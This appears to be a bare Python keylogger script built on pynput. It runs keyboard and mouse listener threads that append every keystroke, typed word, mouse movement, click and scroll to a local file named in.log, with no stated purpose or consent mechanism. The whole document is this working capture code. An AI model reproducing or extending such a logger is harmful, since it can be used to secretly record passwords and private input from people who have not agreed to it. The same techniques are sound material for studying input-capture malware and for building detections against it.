import gc
import threading

from pynput.keyboard import Key, Listener as KeyListener
from pynput.mouse import Listener as MouseListener

gc.enable()

word = " "

def keyboard_target():

    def show(key):
                
        global word

        with open("in.log", "a", encoding="utf-8") as file:

            if "Key" not in str(key):
                word += str(key).replace("'", "")
            
            else:
                file.write(f"--{word}\n\n")

                key = str(key).replace("Key.", "")
                file.write(f"-- {key}\n\n")

                word = " "
    
    with KeyListener(on_press = show) as listener:
        listener.join()
    
def mouse_target():

    def on_move(x, y):
        with open("in.log", "a", encoding="utf-8") as file:
            file.write(f"-- move {x, y}\n\n")
    
    def on_click(x, y, button, pressed):
        with open("in.log", "a", encoding="utf-8") as file:
            file.write(f"-- click {x, y, button, pressed}\n\n")
    
    def on_scroll(x, y, dx, dy):
        with open("in.log", "a", encoding="utf-8") as file:
            file.write(f"-- scrool {x, y, dx, dy}\n\n")
    
    with MouseListener(on_move=on_move, on_click=on_click, on_scroll=on_scroll) as listener:
        listener.join()
    
keyboard_thread = threading.Thread(target=keyboard_target)
mouse_thread = threading.Thread(target=mouse_target)

threads = []

threads.append(keyboard_thread)
threads.append(mouse_thread)

for thread in threads:
    thread.start()

for thread in threads:
    thread.join()
